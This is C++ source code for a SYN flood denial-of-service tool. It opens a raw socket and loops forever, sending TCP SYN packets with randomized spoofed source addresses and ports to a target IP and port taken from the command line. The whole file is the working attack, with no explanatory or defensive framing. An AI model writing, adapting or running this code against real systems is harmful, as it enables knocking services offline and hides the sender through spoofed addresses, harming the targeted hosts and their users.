#include <iostream>
#include <string.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>
#include <time.h>

unsigned short checksum(unsigned short *ptr, int nbytes) {
    long sum;
    unsigned short answer;
    sum = 0;
    while (nbytes > 1) {
        sum += *ptr++;
        nbytes -= 2;
    }
    if (nbytes == 1) sum += *(unsigned char*)ptr;
    sum = (sum >> 16) + (sum & 0xffff);
    sum = sum + (sum >> 16);
    answer = (unsigned short)~sum;
    return answer;
}

struct pseudo_header {
    unsigned int source_address;
    unsigned int dest_address;
    unsigned char placeholder;
    unsigned char protocol;
    unsigned short tcp_length;
};

int main(int argc, char *argv[]) {
    if (argc != 3) {
        std::cerr << "Usage: " << argv[0] << " <target_ip> <target_port>\n";
        return 1;
    }
        
    const char *target_ip = argv[1];
    int target_port = atoi(argv[2]);

    int s = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if (s < 0) {
        perror("Error creating raw socket. Needs sudo/root");
        return 1;
    }

    int one = 1;
    if (setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)) < 0) return 1;
    
    char datagram[4096];
    struct iphdr *iph = (struct iphdr *)datagram;
    struct tcphdr *tcph = (struct tcphdr *)(datagram + sizeof(struct iphdr));
    struct sockaddr_in sin;
    struct pseudo_header psh;

    sin.sin_family = AF_INET;
    sin.sin_port = htons(target_port);
    sin.sin_addr.s_addr = inet_addr(target_ip);
    srand(time(0));

    while (1) {
        memset(datagram, 0, 4096); 
        
        // IP Header
        iph->ihl = 5; 
        iph->version = 4; 
        iph->tos = 0;
        iph->tot_len = sizeof(struct iphdr) + sizeof(struct tcphdr); 
        iph->id = htons(rand()); 
        iph->frag_off = 0;
        iph->ttl = 255; 
        iph->protocol = IPPROTO_TCP; 
        iph->check = 0; 
        iph->saddr = (rand() % 256 << 24) | (rand() % 256 << 16) | (rand() % 256 << 8) | (rand() % 256); // Random Source IP
        iph->daddr = sin.sin_addr.s_addr; 
        iph->check = checksum((unsigned short *)datagram, iph->tot_len);

        // TCP Header
        tcph->source = htons(rand() % 65535); 
        tcph->dest = htons(target_port); 
        tcph->seq = rand(); 
        tcph->ack_seq = 0; 
        tcph->doff = 5; 
        tcph->syn = 1; // SYN flag
        tcph->window = htons(5840);
        tcph->check = 0; 
        tcph->urg_ptr = 0;
        
        // TCP Checksum Calculation
        psh.source_address = iph->saddr;
        psh.dest_address = iph->daddr;
        psh.protocol = IPPROTO_TCP;
        psh.tcp_length = htons(sizeof(struct tcphdr));
        
        char pseudogram[sizeof(struct pseudo_header) + sizeof(struct tcphdr)];
        memcpy(pseudogram, (char*)&psh, sizeof(struct pseudo_header));
        memcpy(pseudogram + sizeof(struct pseudo_header), tcph, sizeof(struct tcphdr));
        tcph->check = checksum((unsigned short*)pseudogram, sizeof(struct pseudo_header) + sizeof(struct tcphdr));

        // Send Packet
        sendto(s, datagram, iph->tot_len, 0, (struct sockaddr *)&sin, sizeof(sin));
    }
    
    close(s);
    return 0;
}
